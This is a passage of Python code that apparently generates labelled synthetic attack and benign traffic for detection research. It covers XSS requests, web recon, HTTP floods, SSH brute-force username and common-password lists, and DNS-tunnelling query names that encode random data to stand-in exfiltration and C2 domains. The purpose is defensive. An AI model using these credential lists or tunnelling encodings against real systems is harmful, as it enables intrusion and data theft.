    elif label == "xss_attack":
        ua = rng.choice(ATTACK_HTTP_UAS + BROWSER_UAS[:3])
        for _ in range(n):
            reqs.append({"method": "GET",
                         "path": f"{rng.choice(XSS_PAGES)}?{rng.choice(XSS_PARAMS)}={quote(xss_payload(rng, variant), safe='')}",
                         "ua": ua})
    elif label == "web_recon":
        tmpl = RECON_UAS[variant]
        for k, p in enumerate(_wordlist(rng, n)):
            reqs.append({"method": rng.choice(["GET"] * 9 + ["HEAD"]) if variant in ("nikto", "nuclei") else "GET",
                         "path": p, "ua": tmpl.format(n=k + 1) if "{n" in tmpl else tmpl})
    elif label == "http_flood":
        ua = rng.choice(BROWSER_UAS + API_UAS)
        targets = [random_page(rng) for _ in range(rng.randint(1, 5))]   # floods hammer a few URLs
        for _ in range(n):
            p = rng.choice(targets)
            if variant == "cache_busting":
                p += ("&" if "?" in p else "?") + rng.choice(["_", "cb", "nocache", "r", "t"]) + "=" + \
                    "".join(rng.choice(string.ascii_lowercase + string.digits) for _ in range(rng.randint(6, 16)))
            reqs.append({"method": "GET", "path": p, "ua": ua})
    else:
        raise ValueError(label)
    return reqs
# --------------------------------------------------------------------------
# SSH
# --------------------------------------------------------------------------
USERNAMES = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy",
             "mallory", "niaj", "olivia", "peggy", "rupert", "sybil", "trent", "victor", "walter",
             "deploy", "ci", "backup", "monitor", "analyst"]
# Usernames seen most in real SSH brute-force logs (honeypot data).
ATTACK_USERS = ["root", "admin", "administrator", "ubuntu", "user", "test", "oracle", "postgres",
                "git", "pi", "ec2-user", "centos", "guest", "support", "ftp", "mysql", "nagios",
                "debian", "ftpuser", "test1", "test2", "user1", "testuser", "deploy", "jenkins", "hadoop",
                "kafka", "elastic", "es", "minecraft", "steam", "dev", "developer", "www", "www-data",
                "web", "webmaster", "apache", "nginx", "tomcat", "docker", "ansible", "vagrant", "zabbix",
                "teamspeak", "ts3", "odoo", "redis", "mongodb", "sysadmin", "operator", "manager", "info",
                "sales", "office", "backup", "service", "server", "student", "teacher", "demo", "temp",
                "user2", "admin1", "adm", "sa", "dbadmin", "postgres1", "gitlab", "nexus", "sonar",
                "frappe", "solr", "spark", "ubnt", "usuario", "alex", "john", "david", "michael", "daniel"]
COMMON_PASSWORDS = ["123456", "password", "12345678", "qwerty", "admin", "letmein", "welcome",
                    "123456789", "P@ssw0rd", "root", "toor", "changeme", "abc123", "Passw0rd!",
                    "iloveyou", "dragon", "master", "1q2w3e4r", "admin123", "test123", "1234", "12345",
                    "111111", "000000", "qwerty123", "password1", "123123", "raspberry", "ubuntu", "default",
                    "support", "guest", "user", "oracle", "postgres", "Welcome1", "Summer2024!", "Admin@123",
                    "P@ssword1", "1qaz2wsx", "zaq12wsx", "pass123", "root123", "server", "Huawei@123"]


def _password(rng):
    return "".join(rng.choice(string.ascii_letters + string.digits + "!@#$%") for _ in range(rng.randint(10, 16)))


def account_password(user):
    """Deterministic 'real' password for each benign account on the test SSH
    server, so benign logins succeed and typos fail."""
    import hashlib  # stable across processes, unlike hash()
    return f"{user}-Pw-{int(hashlib.sha256(user.encode()).hexdigest()[:8], 16) % 100000:05d}"


def leaked_pairs(rng, n):
    """user:password pairs as found in combo lists: mostly emails/handles
    that don't exist here, some real usernames with wrong passwords."""
    out = []
    for _ in range(n):
        if rng.random() < 0.3:
            out.append((rng.choice(USERNAMES), rng.choice(COMMON_PASSWORDS)))
        else:
            out.append((rng.choice(["j.smith", "mike88", "sarah.k", "tom_w", "anna2020", "kevin.l",
                                    "lisa.m", "dan_r", "emma.j", "chris77"]) + str(rng.randint(1, 99)),
                        rng.choice(COMMON_PASSWORDS)))
    return out


# --------------------------------------------------------------------------
# DNS
# --------------------------------------------------------------------------
_SYL = ["ra", "lo", "ne", "ki", "to", "va", "mi", "zen", "pix", "flo", "dat", "net", "ly", "io", "go", "bit",
        "cor", "max", "sol", "ver", "nova", "hub", "box", "lab", "mint", "peak", "wave", "cloud", "shop", "mail",
        "news", "pay", "map", "doc", "chat", "font", "ad", "stat", "sky", "game", "tube", "cast", "code", "learn",
        "bank", "trip", "food", "home", "car", "job", "fit", "med", "edu", "sec", "dev", "app", "byte", "link"]


def _make_sites(n=3000):
    r = random.Random(20261209)
    out, seen = [], set()
    while len(out) < n:
        s = "".join(r.choice(_SYL) for _ in range(r.choice([2, 2, 2, 3])))
        if s not in seen and 4 <= len(s) <= 16:
            seen.add(s)
            out.append(s)
    return out


# A few thousand sites with skewed popularity: a handful of big sites get
# most lookups, a long tail gets the rest (as in real resolver logs).
_SITES = _make_sites()
_SUBS = ["www", "www", "www", "api", "cdn", "img", "static", "m", "login", "auth", "mail", "smtp", "app",
         "assets", "media", "edge", "s3", "events", "telemetry", "push", "status", "docs", "help", "shop"]
_TLDS = ["com", "com", "com", "net", "org", "io", "co", "in", "dev", "app"]


def _benign_domain(rng):
    site = _SITES[min(int(len(_SITES) * rng.random() ** 3), len(_SITES) - 1)]
    tld = _TLDS[sum(map(ord, site)) % len(_TLDS)]   # each site has one TLD, like a real domain
    sub = rng.choice(_SUBS)
    if rng.random() < 0.15:
        sub = f"{sub}{rng.randint(1, 9)}" if rng.random() < 0.5 else f"{sub}.{rng.choice(['eu', 'us', 'ap', 'in'])}"
    return f"{sub}.{site}.{tld}"


BENIGN_QTYPES = [(1, 60), (28, 25), (65, 6), (15, 3), (5, 2), (16, 2), (12, 2)]


def dns_benign(rng, scenario):
    """Return (qname, qtype) for one benign lookup."""
    if scenario == "normal_lookup":
        qt = _weighted(rng, BENIGN_QTYPES)
        if qt == 12:
            return f"{rng.randint(1, 254)}.{rng.randint(0, 255)}.113.203.in-addr.arpa", 12
        return _benign_domain(rng), qt
    if scenario == "cdn_hashed_name":   # hard negative: long random-looking labels
        h = "".join(rng.choice("0123456789abcdef") for _ in range(rng.randint(16, 40)))
        return f"{h}.{rng.choice(['edge.example-cdn.net', 'cloudfront.example.net', 'akamai.example.net'])}", rng.choice([1, 28])
    if scenario == "mail_auth_txt":     # hard negative: TXT lookups by mail servers
        d = f"{rng.choice(_SITES)}.{rng.choice(['com', 'net', 'org'])}"
        return rng.choice([d, f"_dmarc.{d}", f"selector{rng.randint(1, 2)}._domainkey.{d}"]), 16
    raise ValueError(scenario)


DNS_BENIGN_MIX = [("normal_lookup", 90), ("cdn_hashed_name", 7), ("mail_auth_txt", 3)]

TUNNEL_DOMAINS = ["t.exfil-relay.test", "c2.update-check.test", "ns.cdn-sync.test", "d.telemetry-hub.test"]


def dns_tunnel(rng, variant, seq):
    """One tunnelling query. Payload bytes are random (stand-in for the
    exfiltrated data), encoded the way the named tool family encodes them."""
    apex = TUNNEL_DOMAINS[seq % len(TUNNEL_DOMAINS)] if variant == "rotating_domains" else TUNNEL_DOMAINS[0]
    data = bytes(rng.getrandbits(8) for _ in range(rng.randint(20, 45)))
    if variant in ("txt_base32", "rotating_domains"):
        enc = base64.b32encode(data).decode().rstrip("=").lower()
        qtype = 16
    elif variant == "null_hex":
        enc = data.hex()
        qtype = 10
    elif variant == "cname_base64url":
        enc = base64.urlsafe_b64encode(data).decode().rstrip("=").replace("_", "0").replace("-", "1").lower()
        qtype = 5
    elif variant == "a_record_beacon":   # short, periodic, low volume
        enc = data[:6].hex()
        qtype = 1
    else:
        raise ValueError(variant)
    labels = [enc[i:i + 63] for i in range(0, len(enc), 63)]
    return f"{seq:x}." + ".".join(labels) + "." + apex, qtype


def _weighted(rng, pairs):
    total = sum(w for _, w in pairs)
    x = rng.uniform(0, total)
    for v, w in pairs:
        x -= w
        if x <= 0:
            return v
    return pairs[-1][0]


weighted = _weighted
